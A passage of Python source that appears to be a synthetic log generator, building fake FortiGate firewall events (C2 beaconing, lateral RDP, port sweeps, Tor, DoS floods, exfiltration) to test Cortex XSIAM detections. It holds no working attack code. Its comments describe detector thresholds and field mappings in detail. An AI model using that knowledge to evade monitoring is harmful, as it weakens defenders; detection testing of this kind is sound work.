            "FTNTFGTlogdesc":           "Forward traffic" if act != "deny" else "Forward traffic denied",
            "FTNTFGTsrcintfrole":       "lan",
            "FTNTFGTdstintfrole":       "lan",
            "externalId":               _session_id(),
            "outcome":                  "success" if act == "accept" else "failed",
            "msg":                      f"Lateral {act} to {dst_ip}:{lateral_port}",
        }
        logs.append(_format_fortinet_cef(
            config,
            "0000000013",
            "traffic", "forward",
            "notice",
            fields
        ))
    return logs


def _simulate_new_admin_behavior(config, src_ip, user, shost, session_context=None):
    """One workstation opens administrative sessions to many NEW internal destinations.

    XSIAM's NDR lateral-movement analytics profiles, per source host, the set of
    (destination, administrative port) pairs that host has used before, and alerts
    when the number of previously unseen pairs inside a 12-hour window is
    uncharacteristically high for that host. Breadth over new destinations is the
    signal — repeating destinations the host already reached counts for nothing.

    Emits 13-15 accepted sessions over SSH/TFTP/rexec/telnets, each to a destination
    from the dedicated management segment that no host has reached on an
    administrative port, spread over 1-2 hours so the burst never lands on a single
    timestamp. The source is a real internal workstation with its own traffic
    baseline — a freshly minted address has no profile to deviate from.

    Triggers XSIAM: "New Administrative Behavior".
    """
    if not shost:
        _u, shost = _get_user_and_host_info(config, src_ip, session_context)
        user = user if user and user != "unknown" else _u
    print(f"    - Fortinet Module simulating: New Administrative Behavior from {shost or src_ip}")

    forti_conf = _get_config(config)
    lan_iface  = forti_conf.get("interface_lan", "port10")

    n_sessions = random.randint(13, 15)
    targets    = _next_admin_targets(n_sessions)
    ports      = _admin_port_sequence(n_sessions)

    # A second operator account on part of the run: administrative sweeps are
    # usually run under a shared/secondary credential rather than one identity.
    alt_user = None
    if session_context:
        alt_info = get_random_user(session_context, preferred_device_type="workstation")
        if alt_info and alt_info["username"] != user:
            alt_user = alt_info["username"]

    span_seconds = random.randint(70, 140) * 60
    base_epoch   = time.time() - span_seconds
    step         = (span_seconds - 120) / max(n_sessions - 1, 1)

    logs = []
    for i, (dest_ip, port) in enumerate(zip(targets, ports)):
        service, app, appid, appcat, apprisk = _ADMIN_SERVICE_PORTS[port]
        duration = random.randint(20, 900)
        ev_user  = alt_user if (alt_user and random.random() < 0.3) else user

        # dhost stays unset: these destinations have no resolved name and an address
        # in a hostname field makes XSIAM invent a host by that name.
        fields = _base_traffic_fields(
            config, src_ip, shost, ev_user, dest_ip, None, "6", port, "accept",
            duration_s=duration, src_country="Reserved", dst_country="Reserved",
        )
        # The parse rule derives _time as eventtime - duration, so the session start
        # lands where intended only if the duration is added back here.
        event_epoch = base_epoch + step * i + random.uniform(0, 45)
        fields.update({
            "FTNTFGTeventtime":         int((event_epoch + duration) * 1_000_000_000),
            "app":                      app,
            "FTNTFGTapp":               app,
            "FTNTFGTappid":             appid,
            "FTNTFGTappcat":            appcat,
            "FTNTFGTapprisk":           apprisk,
            "FTNTFGTservice":           service,
            "deviceOutboundInterface":  lan_iface,
            "FTNTFGTsrcintfrole":       "lan",
            "FTNTFGTdstintfrole":       "lan",
            "out":                      random.randint(2000, 90000),
            "in":                       random.randint(2000, 250000),
            "externalId":               _session_id(),
            "msg":                      f"Administrative session {app} {src_ip} -> {dest_ip}:{port}",
        })
        logs.append(_format_fortinet_cef(
            config, "0000000013", "traffic", "forward", "notice", fields))
    return logs


def _simulate_tor_connection(config, src_ip, user, shost):
    """DNS precursor + Tor connection — returns list."""
    print(f"    - Fortinet Module simulating: Tor connection from {src_ip}")
    tor_nodes  = _live_tor_nodes(config)
    _tor_entry = None
    if tor_nodes:
        _tor_entry = random.choice(tor_nodes)
        tor_ip = _tor_entry.get("ip", _random_external_ip()) if isinstance(_tor_entry, dict) else _tor_entry
    else:
        tor_ip = _random_external_ip()
    tor_country = _tor_exit_country(_tor_entry)
    tor_port  = random.choices([443, 9001, 9030], weights=[60, 30, 10])[0]
    duration_s = random.randint(60, 3600)

    logs = [_dns_precursor(config, src_ip, user, shost, "torproject.org")]

    fields = _base_traffic_fields(
        config, src_ip, shost, user, tor_ip, None, "6", tor_port, "accept",
        duration_s=duration_s, dst_country=tor_country
    )
    fields.update({
        "out":              random.randint(10000, 100000),
        "in":               random.randint(50000, 500000),
        "FTNTFGTsentpkt":   random.randint(50, 500),
        "FTNTFGTrcvdpkt":   random.randint(200, 2000),
        "app":              "Tor" if tor_port != 443 else "HTTPS",
        "FTNTFGTapp":       "Tor",
        "FTNTFGTappid":     15565,
        "FTNTFGTappcat":    "Proxy",
        "FTNTFGTapprisk":   "critical",
        "FTNTFGTapplist":   _get_config(config).get("applist", "g-default"),
        "msg":              f"Connection to Tor exit node {tor_ip}:{tor_port}",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


try:
    from modules.session_utils import beacon_targets as _beacon_targets
except ImportError:
    from session_utils import beacon_targets as _beacon_targets
# Persists across restarts (state/beacon_targets.json): a source keeps its C2, as a
# real implant does, so recurring-access detectors can see the pair on many days.
_beacon_target_map = _beacon_targets("fortinet_fortigate")


def _simulate_dns_c2_beacon(config, src_ip, user, shost):
    """
    DNS beaconing to suspected C2 resolver_ip — repeated queries (returns list).
    Signal: regularity and volume of DNS queries to same suspicious resolver_ip.
    """
    # Recurring-access detectors need the SAME host on many days; a random pick among
    # ~500 users almost never repeats. One of a few fixed hosts (session_utils.recurring_host).
    try:
        from modules.session_utils import recurring_host
    except ImportError:
        from session_utils import recurring_host
    _h = recurring_host("fortinet_fortigate:dns_c2_beacon")
    if _h:
        src_ip, user, shost = _h
    print(f"    - Fortinet Module simulating: DNS C2 beacon from {src_ip}")
    forti_conf   = _get_config(config)
    # Eight curated DGA names meant a "beacon to an algorithmic domain" detector saw
    # eight labels forever. dga_domain() is effectively unique per draw; the curated
    # pool stays the head via threat_domains.pick.
    dga_domains  = forti_conf.get("dga_beacon_domains",
                                   forti_conf.get("malicious_dns_domains", ["asdfqwerlkj.info"]))
    # Stable resolver_ip + C2 base domain per source so successive runs recur to the same
    # rare destination; only the DGA subdomain varies (genuine beacon behaviour).
    target = _beacon_target_map.get(src_ip)
    if not target:
        target = (rare_external_ip(intel=True),
                  threat_domains.pick(config, pool_key="dga_beacon_domains",
                                      section="fortinet_config")
                  if config else random.choice(dga_domains))   # rare resolver_ip
        _beacon_target_map[src_ip] = target
    resolver_ip, base_domain = target
    query_count  = random.randint(15, 40)
    logs         = []

    for _ in range(query_count):
        # Each beacon uses a DGA subdomain of the same C2 domain
        subdomain = f"{uuid.uuid4().hex[:8]}.{base_domain}"
        qtype     = random.choices(["A", "TXT", "MX"], weights=[50, 35, 15])[0]
        fields    = {
            "src":              src_ip,
            "spt":              random.randint(49152, 65535),
            "shost":            shost,
            "suser":            user,
            "dst":              resolver_ip,
            "dpt":              53,
            "proto":            "17",
            "act":              "passthrough",
            "app":              "DNS",
            "FTNTFGTeventtype": "dns-query",
            "FTNTFGTqname":     subdomain,
            "FTNTFGTqtype":     qtype,
            "FTNTFGTqclass":    "IN",
            "FTNTFGTpolicyid":  forti_conf.get("default_policy_id", "1"),
            "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
            "FTNTFGTsrccountry":"Reserved",
            "FTNTFGTdstcountry": random.choice(_EXT_LOCATIONS)["country"],
            "FTNTFGTduration":  0,
            "out":              random.randint(50, 100),
            "in":               random.randint(50, 150),
            "FTNTFGTsentpkt":   1,
            "FTNTFGTrcvdpkt":   1,
            "FTNTFGTosname":    random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":    _random_mac(shost),
            "FTNTFGTservice":   "DNS",
            "FTNTFGTlogdesc":   "DNS response",
            "FTNTFGTsrcintfrole": "lan",
            "FTNTFGTdstintfrole": "wan",
            "externalId":       _session_id(),
            "outcome":          "success",
            "msg":              f"DNS query for suspicious domain {subdomain}",
        }
        logs.append(_format_fortinet_cef(config, "1501054802", "dns", "dns-query", "warning", fields))
    return logs


def _simulate_server_outbound_http(config, server_ip=None, dst_ip=None):
    """DNS precursor + server outbound HTTP — returns list. A scenario passes its
    compromised server and its attacker as the destination."""
    print(f"    - Fortinet Module simulating: Server outbound HTTP")
    servers     = config.get("internal_servers", ["10.0.10.50"])
    try:
        from modules.session_utils import stable_subset
    except ImportError:
        from session_utils import stable_subset
    src_ip      = server_ip or random.choice(stable_subset(servers, "fortinet_fortigate:server_outbound_http") or servers)
    if not dst_ip:
        dst_ip  = _beacon_target_map.get(f"srvhttp::{src_ip}") or rare_external_ip()
        _beacon_target_map[f"srvhttp::{src_ip}"] = dst_ip
    geo         = _ext_geo()
    duration_s  = random.randint(5, 120)
    domain      = random.choice(["cdn-update.biz", "api-sync.net", "telemetry-relay.com"])

    logs = [_dns_precursor(config, src_ip, "N/A", None, domain, dst_ip)]

    fields = _base_traffic_fields(
        config, src_ip, None, "N/A", dst_ip, None, "6", 80, "accept",
        duration_s=duration_s, dst_country=geo["country"],
        dst_city=geo["city"], dst_region=geo["region"],
        src_os=random.choice(_SRC_OS_SERVER)
    )
    fields.update({
        "app":              "HTTP",
        "FTNTFGTapp":       "HTTP",
        "FTNTFGTappid":     15893,
        "FTNTFGTappcat":    "Network.Service",
        "FTNTFGTapprisk":   "medium",
        "FTNTFGTsrccountry": "Reserved",
        "FTNTFGTdstcountry": geo["country"],
        "FTNTFGTdstcity":   geo["city"],
        "FTNTFGTdstosname": "Unknown",
        "FTNTFGThttpmethod":"GET",
        "requestClientApplication": random.choice(_SUSPICIOUS_UA),
        "msg":              f"Anomalous outbound HTTP from internal server {src_ip}",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


def _simulate_rdp_lateral(config, src_ip, user, shost, session_context=None):
    """
    Workstation RDP to MULTIPLE internal hosts — lateral movement.

    This is a UEBA behavioral detection: a single RDP is background noise, but one
    workstation opening RDP (3389) to many internal hosts it never normally touches —
    most blocked, a few succeeding — is the anomaly (breadth is the signal). Generates
    5-10 RDP connections from the same source to DISTINCT internal destinations.
    Returns list of log strings (multi-event).
    """
    print(f"    - Fortinet Module simulating: RDP lateral movement (multi-host) from {src_ip}")
    forti_conf = _get_config(config)
    lan_iface  = forti_conf.get("interface_lan", "port10")

    # Distinct internal RDP targets — prefer real workstations from session context.
    targets = []
    if session_context:
        for _ in range(30):
            peer = get_random_user(session_context, preferred_device_type="workstation")
            if peer and peer.get("ip") and peer["ip"] != src_ip and peer["ip"] not in targets:
                targets.append(peer["ip"])
            if len(targets) >= 10:
                break
    servers       = [s for s in config.get("internal_servers", ["10.0.10.51"]) if s != src_ip]
    internal_nets = config.get("internal_networks", ["10.0.10.0/24"])
    n_targets     = random.randint(5, 10)
    while len(targets) < n_targets:
        if servers and random.random() < 0.4:
            cand = random.choice(servers)
        else:
            try:
                cand = rand_ip_from_network(ip_network(random.choice(internal_nets), strict=False))
            except Exception:
                cand = f"10.0.10.{random.randint(20, 250)}"
        if cand != src_ip and cand not in targets:
            targets.append(cand)

    def _rdp_event(dst_ip, act):
        ok = act == "accept"
        fields = {
            "src":                      src_ip,
            "spt":                      random.randint(49152, 65535),
            "shost":                    shost,
            "suser":                    user,
            "dst":                      dst_ip,
            "dpt":                      3389,
            "proto":                    "6",
            "act":                      act,
            "app":                      "RDP",
            "deviceInboundInterface":   lan_iface,
            "deviceOutboundInterface":  lan_iface,
            "FTNTFGTpolicyid":          forti_conf.get("default_policy_id", "1") if ok else "0",
            "FTNTFGTpolicyname":        forti_conf.get("default_policy_name", "allow-outbound") if ok else "implicit-deny",
            "FTNTFGTsrccountry":        "Reserved",
            "FTNTFGTdstcountry":        "Reserved",
            "FTNTFGTduration":          random.randint(10, 3600) if ok else 0,
            "out":                      random.randint(5000, 500000) if ok else 0,
            "in":                       random.randint(10000, 1000000) if ok else 0,
            "FTNTFGTsentpkt":           random.randint(10, 1000) if ok else 1,
            "FTNTFGTrcvdpkt":           random.randint(20, 2000) if ok else 0,
            "FTNTFGTosname":            random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTdstosname":         random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":            _random_mac(shost),
            "FTNTFGTservice":           "RDP",
            "FTNTFGTlogdesc":           "Forward traffic" if ok else "Forward traffic denied",
            "FTNTFGTsrcintfrole":       "lan",
            "FTNTFGTdstintfrole":       "lan",
            "externalId":               _session_id(),
            "outcome":                  "success" if ok else "failed",
            "msg":                      f"RDP {act} from {src_ip} to {dst_ip}:3389",
        }
        return _format_fortinet_cef(config,
            "0000000013",
            "traffic", "forward", "notice", fields)

    logs = []
    for dst_ip in targets:
        # Lateral movement: most RDP attempts blocked; a few reachable hosts succeed.
        act = random.choices(["deny", "accept"], weights=[60, 40])[0]
        logs.append(_rdp_event(dst_ip, act))
    return logs


def _simulate_app_control_block(config, src_ip, user, shost):
    """Outbound connection blocked by application control policy — utm:app-ctrl."""
    print(f"    - Fortinet Module simulating: App control block from {src_ip}")
    forti_conf  = _get_config(config)
    app_entry   = random.choice(_APP_CONTROL_BLOCKS)
    dst_ip      = _random_external_ip()
    geo         = _ext_geo()
    dpt         = random.choice([443, 80, 8080, 6881, 9001])

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, None, "6", dpt, "blocked",
        dst_country=geo["country"], dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        "app":              app_entry["app"],
        "FTNTFGTeventtype": "app-ctrl-all",
        "FTNTFGTapp":       app_entry["app"],
        "FTNTFGTappid":     app_entry["appid"],
        "FTNTFGTappcat":    app_entry["category"],
        "FTNTFGTapprisk":   app_entry["risk"],
        "FTNTFGTapplist":   forti_conf.get("applist", "g-default"),
        "FTNTFGTincidentserialno": str(random.randint(100000000, 1999999999)),
        "FTNTFGTprofile":   forti_conf.get("app_ctrl_profile", "default-app-ctrl"),
        "FTNTFGTlogdesc":   "Application blocked",
        "act":              "blocked",
        "FTNTFGTutmaction": "blocked",
        "FTNTFGTdstcountry": geo["country"],
        "FTNTFGTdstcity":   geo["city"],
        "outcome":          "failed",
        "msg":              f"Application {app_entry['app']} blocked by policy (risk: {app_entry['risk']})",
    })
    return _format_fortinet_cef(config, "1059028992", "utm", "app-ctrl", "warning", fields)


def _simulate_rare_domain_communication(config, src_ip, user, shost):
    """ALLOWED web session from a workstation to a domain nobody in the org has ever
    resolved — XSIAM "Abnormal Communication to a Rare Domain" (single event, NDR C2
    Detection; variations for an attack-platform port and a less common port).

    NEW 2026-09-17 — the analytic successor to webfilter_block, which stays as vendor
    noise. webfilter_block cannot fire: it is a BLOCK (no
    communication happened), its "domains" come from a small fixed config map that
    recurs every run, and its destination was the ambient IP pool.

    FortiGate is one of only two firewall datasets whose domain reaches XDM
    (xdm.target.url from `request`, xdm.network.dns.dns_question.name from DNS). Emits
    the DNS precursor for the name, a passthrough utm:webfilter record, and the
    traffic:forward accept, to a fresh session_utils.rare_domain() hosted on a
    rare-pool IP. 25% of the time on a less common / attack-platform port.
    """
    domain = rare_domain()
    dst_ip = rare_external_ip()
    dpt    = random.choices([443, 8443, 4443, 8080, 4444], weights=[75, 8, 7, 6, 4])[0]
    logs   = [_dns_precursor(config, src_ip, user, shost, domain, dst_ip)]

    wf = _base_traffic_fields(config, src_ip, shost, user, dst_ip, domain, "6", dpt, "passthrough",
                              duration_s=random.randint(2, 40))
    wf.update({
        "app": "HTTPS", "act": "passthrough", "FTNTFGTutmaction": "passthrough",
        "FTNTFGTeventtype": "ftgd_allow",
        "FTNTFGTlogdesc": "URL belongs to an allowed category in policy",
        "FTNTFGTcatdesc": "Newly Observed Domain",
        "request": f"https://{domain}/", "FTNTFGThttpmethod": "GET", "FTNTFGThttpcode": "200",
        "requestClientApplication": random.choice(_BROWSER_UA),
        "outcome": "success", "msg": f"URL visited: https://{domain}/",
    })
    logs.append(_format_fortinet_cef(config, "0316013057", "utm", "webfilter", "notice", wf))

    tr = _base_traffic_fields(config, src_ip, shost, user, dst_ip, domain, "6", dpt, "accept",
                              duration_s=random.randint(2, 40))
    tr.update({"app": "HTTPS", "request": f"https://{domain}/",
               "out": random.randint(800, 6_000), "in": random.randint(2_000, 60_000),
               "msg": f"HTTPS session to {domain}"})
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", tr))
    return logs


# Peer ports a BitTorrent client actually uses: the classic 6881-6889 range, the
# uTorrent/Transmission default 51413, and DHT on the same ports over UDP.
_BT_PORTS = [6881, 6882, 6883, 6884, 6885, 6886, 6887, 6888, 6889, 51413]


def _simulate_torrent_client(config, src_ip, user, shost):
    """A workstation running a BitTorrent client — XSIAM "A Torrent client was
    detected on a host": "The host produced traffic consistent with the BitTorrent
    protocol."

    NEW 2026-09-17 — the analytic successor to app_control_block, which stays as vendor
    noise. app_control_block could not fire: it was a single BLOCKED event (no BitTorrent
    traffic ever flowed), and it put the app name in FTNTFGTapp — the FortiGate XIF
    maps xdm.network.application_protocol from `app` (measured: `app` and XDM agree
    row-for-row; FTNTFGTapp never reaches it).

    Now: 12-30 ALLOWED sessions to distinct peers on BitTorrent ports, ~40% UDP (DHT /
    uTP), app="BitTorrent" in the field XSIAM reads, spread across 5-20 minutes.
    """
    print(f"    - Fortinet Module simulating: BitTorrent client on {src_ip}")
    now  = time.time()
    logs = []
    for _ in range(random.randint(12, 30)):
        udp  = random.random() < 0.4
        peer = _random_external_ip() if random.random() < 0.5 else rare_external_ip()
        dpt  = random.choice(_BT_PORTS)
        f = _base_traffic_fields(config, src_ip, shost, user, peer, None,
                                 "17" if udp else "6", dpt, "accept",
                                 duration_s=random.randint(5, 900))
        f.update({
            "app": "BitTorrent", "FTNTFGTapp": "BitTorrent", "FTNTFGTappid": 15001,
            "FTNTFGTappcat": "P2P", "FTNTFGTapprisk": "high",
            "FTNTFGTservice": "udp/" + str(dpt) if udp else "tcp/" + str(dpt),
            "out": random.randint(20_000, 4_000_000), "in": random.randint(50_000, 12_000_000),
            "FTNTFGTeventtime": int((now - random.randint(0, 1200)) * 1_000_000_000),
            "msg": f"BitTorrent peer session to {peer}:{dpt}",
        })
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", f))
    return logs


# ── Analytic detectors added 2026-09-18 (Tier 1-3 coverage; see docs/firewall-analytics.md) ──

def _fg_conn(config, src, dst, dpt, app, act, user=None, shost=None,
             in_role="lan", out_role="wan", proto="6", out_b=None, in_b=None,
             duration_s=None, event_time=None, appcat="Network.Service", apprisk="elevated",
             dst_country="United States", logdesc="Forward traffic"):
    """Compact FortiGate traffic:forward event builder for the added detectors.

    `app` lands in the `app` field, which FortiGate's XIF maps to
    xdm.network.application_protocol (measured 2026-09-17). in_role/out_role set the
    interface roles: lan->wan outbound, wan->lan inbound (New FTP Server), lan->lan
    east-west (Port Sweep, DC SMB).
    """
    forti_conf = _get_config(config)
    iface = {"lan": forti_conf.get("interface_lan", "port10"),
             "wan": forti_conf.get("interface_wan", "port1")}
    f = {
        "src": src, "spt": random.randint(49152, 65535), "shost": shost, "suser": user,
        "dst": dst, "dpt": dpt, "proto": proto, "app": app, "act": act,
        "deviceInboundInterface": iface[in_role], "deviceOutboundInterface": iface[out_role],
        "FTNTFGTpolicyid": forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname": logdesc.replace(" ", "_"),
        "FTNTFGTapp": app, "FTNTFGTappcat": appcat, "FTNTFGTapprisk": apprisk,
        "FTNTFGTsrccountry": "Reserved" if in_role == "lan" else dst_country,
        "FTNTFGTdstcountry": dst_country if out_role == "wan" else "Reserved",
        "FTNTFGTduration": (duration_s if duration_s is not None else random.randint(1, 60)),
        "out": out_b if out_b is not None else random.randint(200, 5000),
        "in": in_b if in_b is not None else random.randint(2000, 50000),
        "FTNTFGTsentpkt": random.randint(2, 40), "FTNTFGTrcvdpkt": random.randint(5, 80),
        "FTNTFGTosname": random.choice(_SRC_OS_WINDOWS), "FTNTFGTsrcmac": _random_mac(shost),
        "FTNTFGTservice": _port_to_service(dpt) or app,
        "FTNTFGTlogdesc": logdesc,
        "FTNTFGTsrcintfrole": in_role, "FTNTFGTdstintfrole": out_role,
        "externalId": _session_id(),
        "outcome": "success" if act in ("accept", "allow", "passthrough") else "failed",
        "msg": f"{act} {app} {src} -> {dst}:{dpt}",
    }
    if event_time is not None:
        f["FTNTFGTeventtime"] = int(event_time * 1_000_000_000)
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward",
                                "notice" if act == "accept" else "warning", f)


# Privileged ports only. The Cortex "Port Sweep" analytic counts connections to many
# hosts "using privileged ports that serve a well-defined function"; privileged means
# below 1024. This pool used to include 1433 (MSSQL) and 3389 (RDP), so a quarter of
# sweeps -- in all four firewall modules, which shared the list -- could never satisfy
# the detector. RDP and MSSQL sweeps are real attacker behaviour, but they belong to
# the RDP/SQL analytics, not to Port Sweep.
_FG_SWEEP_PORTS = [21, 22, 23, 88, 135, 139, 389, 445, 636]


def _simulate_port_sweep(config, src_ip, user, shost):
    """One internal host probing the SAME privileged port across MANY internal hosts in
    several subnets — XSIAM "Port Sweep" (mirror of Port Scan; needs only
    source/destination/port). Returns list."""
    print(f"    - Fortinet Module simulating: Port Sweep from {src_ip}")
    port = random.choice(_FG_SWEEP_PORTS)
    try:
        from modules.session_utils import sweep_targets
    except ImportError:
        from session_utils import sweep_targets
    # Known live hosts over several /24s (session_utils.sweep_targets): random
    # addresses in the /16s are hosts the analytics engine has never seen.
    targets = set(sweep_targets(config, exclude={src_ip}))
    responders = set(random.sample(sorted(targets), max(1, int(len(targets) * random.uniform(0.10, 0.30)))))
    now = time.time(); window = random.randint(120, 600)
    logs = []
    for dst in targets:
        ok = dst in responders
        logs.append(_fg_conn(config, src_ip, dst, port, _port_to_service(port) or "tcp/" + str(port),
                             "accept" if ok else "deny", user=user, shost=shost,
                             in_role="lan", out_role="lan",
                             out_b=(random.randint(200, 4000) if ok else 40),
                             in_b=(random.randint(400, 20000) if ok else 0),
                             duration_s=(random.randint(2, 45) if ok else 0),
                             event_time=now - random.randint(0, window),
                             logdesc="Forward traffic" if ok else "Forward traffic denied"))
    return logs


def _simulate_dc_smb_outbound(config, src_ip, user, shost):
    """SMB from a DOMAIN CONTROLLER to a workstation — XSIAM "Suspicious SMB connection
    from domain controller". Normal direction is workstation->DC. The source must be a
    host XSIAM already sees as a DC, so it comes from _get_domain_controllers(). Returns
    list."""
    dcs = _get_domain_controllers(config)
    if not dcs:
        return None
    dc_ip = random.choice(dcs)
    print(f"    - Fortinet Module simulating: DC->workstation SMB from {dc_ip}")
    nets = config.get("internal_networks", ["192.168.1.0/24"])
    try:
        target = rand_ip_from_network(ip_network(random.choice(nets), strict=False))
    except Exception:
        target = "192.168.1.101"
    logs = []
    for _ in range(random.randint(2, 4)):
        logs.append(_fg_conn(config, dc_ip, target, 445, "SMB", "accept", user="SYSTEM",
                             in_role="lan", out_role="lan", appcat="Network.Service",
                             out_b=random.randint(5_000, 50_000), in_b=random.randint(5_000, 200_000),
                             duration_s=random.randint(5, 60), logdesc="Forward traffic"))
    return logs


def _simulate_new_ftp_server(config, src_ip, user, shost):
    """An internal host begins SERVING inbound FTP — XSIAM "New FTP Server" (and its
    "from an external source" variation). 3-6 distinct external clients connect INBOUND
    to an internal host on TCP/21. This is the correct shape; ftp_large_exfil (outbound
    upload) was reclassified 2026-09-18. Returns list."""
    print("    - Fortinet Module simulating: New FTP Server (inbound TCP/21)")
    servers = config.get("internal_servers", [])
    try:
        from modules.session_utils import new_ftp_server_host
    except ImportError:
        from session_utils import new_ftp_server_host
    ftp_ip = new_ftp_server_host(config)   # never a hot internal_servers host: see helper
    now = time.time()
    logs = []
    for _ in range(random.randint(3, 6)):
        client = _random_external_ip()
        logs.append(_fg_conn(config, client, ftp_ip, 21, "FTP", "accept", user=None,
                             in_role="wan", out_role="lan",
                             out_b=random.randint(2_000, 20_000),
                             in_b=random.randint(50_000, 5_000_000),
                             duration_s=random.randint(10, 300),
                             event_time=now - random.randint(0, 600),
                             dst_country="Reserved", logdesc="Forward traffic"))
    return logs


_FG_RARE_APPID_PORTS = [443, 8443, 993, 465]


def _simulate_rare_appid(config, src_ip, user, shost):
    """A recognisable application on a port it does not belong on, to a RARE destination
    — XSIAM "Rare AppID usage to a rare destination". FortiGate DPI identifies the app
    regardless of port; the mismatch + rare dest is the signal. Returns list."""
    print("    - Fortinet Module simulating: Rare AppID to rare destination")
    app = random.choice(["SSH", "RDP", "SMTP", "IRC"])
    dpt = random.choice(_FG_RARE_APPID_PORTS)
    dst = rare_external_ip()
    now = time.time()
    logs = []
    for _ in range(random.randint(1, 3)):
        logs.append(_fg_conn(config, src_ip, dst, dpt, app, "accept", user=user, shost=shost,
                             appcat="unscanned", apprisk="high",
                             out_b=random.randint(20_000, 2_000_000),
                             in_b=random.randint(20_000, 2_000_000),
                             duration_s=random.randint(60, 1800),
                             event_time=now - random.randint(0, 600),
                             logdesc="Forward traffic"))
    return logs


def _simulate_abnormal_rdp_rare_host(config, src_ip, user, shost):
    """A single RDP session from a seldom-seen internal host to a seldom-targeted one —
    XSIAM "Abnormal RDP session to a remote host from a rarely seen host". Source from a
    stable rare-source pool (an ordinary workstation carries too much traffic to be
    "rarely seen"); destination from rare_internal_host(). Returns list of 1-2."""
    # The rare host speaks for itself: no borrowed employee identity, and a hostname of
    # its own (see session_utils.stable_rare_sources for why both matter).
    try:
        from modules.session_utils import rare_source_host
    except ImportError:
        from session_utils import rare_source_host
    src, src_host = rare_source_host(config, "fortinet_fortigate")
    dst = rare_internal_host(config, exclude=(src,))
    print(f"    - Fortinet Module simulating: Abnormal RDP from rare host {src} -> {dst}")
    logs = [_fg_conn(config, src, dst, 3389, "RDP", "accept", user=None, shost=src_host,
                     in_role="lan", out_role="lan", appcat="Remote.Access", apprisk="high",
                     out_b=random.randint(50_000, 3_000_000), in_b=random.randint(200_000, 5_000_000),
                     duration_s=random.randint(120, 2400), logdesc="Forward traffic")]
    return logs


def _simulate_rare_smtp_session(config, src_ip, user, shost):
    """A workstation opening an SMTP/S session to a mail server it has never used — XSIAM
    "Rare SMTP/S Session". Distinct from smtp_spray (many servers): ONE rare server, a
    normal-looking single session. app=SMTP/SMTPS carries the AppID. Returns list."""
    print("    - Fortinet Module simulating: Rare SMTP/S session")
    smtps = random.random() < 0.5
    dpt, app = (465, "SMTPS") if smtps else (25, "SMTP")
    dst = rare_external_ip()
    logs = [_fg_conn(config, src_ip, dst, dpt, app, "accept", user=user, shost=shost,
                     appcat="Email", apprisk="medium",
                     out_b=random.randint(2_000, 200_000), in_b=random.randint(500, 5_000),
                     duration_s=random.randint(1, 30), logdesc="Forward traffic")]
    return logs


def _simulate_dos_anomaly(config, src_ip=None, user=None, shost=None):
    """DoS-sensor flood detection — utm:anomaly (Fortinet DoS policy).

    Genuine FortiGate: type=utm subtype=anomaly eventtype=anomaly. An external
    attacker floods an internal server; the DoS policy clears sessions once the
    rate crosses the configured threshold. Models icmp/syn/udp/session floods.
    """
    forti_conf = _get_config(config)
    ext_ip     = _random_external_ip()
    geo        = _ext_geo()
    dst_ip     = random.choice(config.get("internal_servers", ["172.16.200.55"]))
    print(f"    - Fortinet Module simulating: DoS anomaly (flood) from {ext_ip}")

    # (attack name, proto, service/app, dst port, uses ICMP fields)
    anomalies = [
        ("icmp_flood",     "1",  "PING",  0,   True),
        ("tcp_syn_flood",  "6",  "HTTP",  80,  False),
        ("udp_flood",      "17", "DNS",   53,  False),
        ("ip_dst_session", "6",  "HTTPS", 443, False),
    ]
    attack, proto, service, dport, uses_icmp = random.choice(anomalies)
    attack_id = random.randint(16777000, 16778000)
    count     = random.randint(51, 5000)
    threshold = random.choice([50, 100, 250, 1000])

    fields = {
        "src":                     ext_ip,
        "dst":                     dst_ip,
        "dpt":                     dport or None,
        "proto":                   proto,
        "app":                     service,
        "act":                     "clear_session",
        "FTNTFGTeventtype":        "anomaly",
        "FTNTFGTseverity":         "critical",
        "FTNTFGTattack":           attack,
        "FTNTFGTattackid":         attack_id,
        "FTNTFGTpolicyid":         forti_conf.get("dos_policy_id", "1"),
        "FTNTFGTpolicytype":       "DoS-policy",
        "FTNTFGTref":              f"http://www.fortinet.com/ids/VID{attack_id}",
        "FTNTFGTlogdesc":          "Anomaly was detected",
        "cnt":                     count,
        "deviceInboundInterface":  forti_conf.get("interface_wan", "port1"),
        "deviceOutboundInterface": forti_conf.get("interface_lan", "port10"),
        "FTNTFGTsrcintfrole":      "wan",
        "FTNTFGTdstintfrole":      "lan",
        "FTNTFGTsrccountry":       geo["country"],
        "FTNTFGTsrccity":          geo["city"],
        "FTNTFGTsrcregion":        geo["region"],
        "FTNTFGTdstcountry":       "Reserved",
        "FTNTFGTduration":         0,
        "FTNTFGTcrscore":          str(random.randint(30, 50)),
        "FTNTFGTCRlevel":          "critical",
        "externalId":              _session_id(),
        "outcome":                 "failed",
        "msg":                     f"anomaly: {attack}, {count} > threshold {threshold}",
    }
    if uses_icmp:
        fields.update({
            "FTNTFGTicmpid":   f"0x{random.randint(0, 65535):04x}",
            "FTNTFGTicmptype": "0x08",
            "FTNTFGTicmpcode": "0x00",
        })
    return _format_fortinet_cef(config, "0720018433", "utm", "anomaly", "alert", fields)


def _simulate_dlp_block(config, src_ip, user, shost):
    """DNS precursor + outbound upload + DLP block — multi-log exfil chain (returns list).

    Models a data-exfiltration sequence sharing one session id: the host resolves a
    file-sharing domain, opens an outbound HTTPS upload session (traffic:forward,
    accepted at the network layer), then the FortiGate DLP sensor matches a
    sensitive-content rule and blocks the transfer (utm:dlp). Returns
    [dns, traffic:forward, utm:dlp] — conversation-complete for exfil scenarios.
    Genuine FortiGate: type=utm subtype=dlp eventtype=dlp.
    """
    forti_conf  = _get_config(config)
    geo         = _ext_geo()
    exfil_dests = config.get("exfiltration_destinations") or [{}]
    dest        = random.choice(exfil_dests)
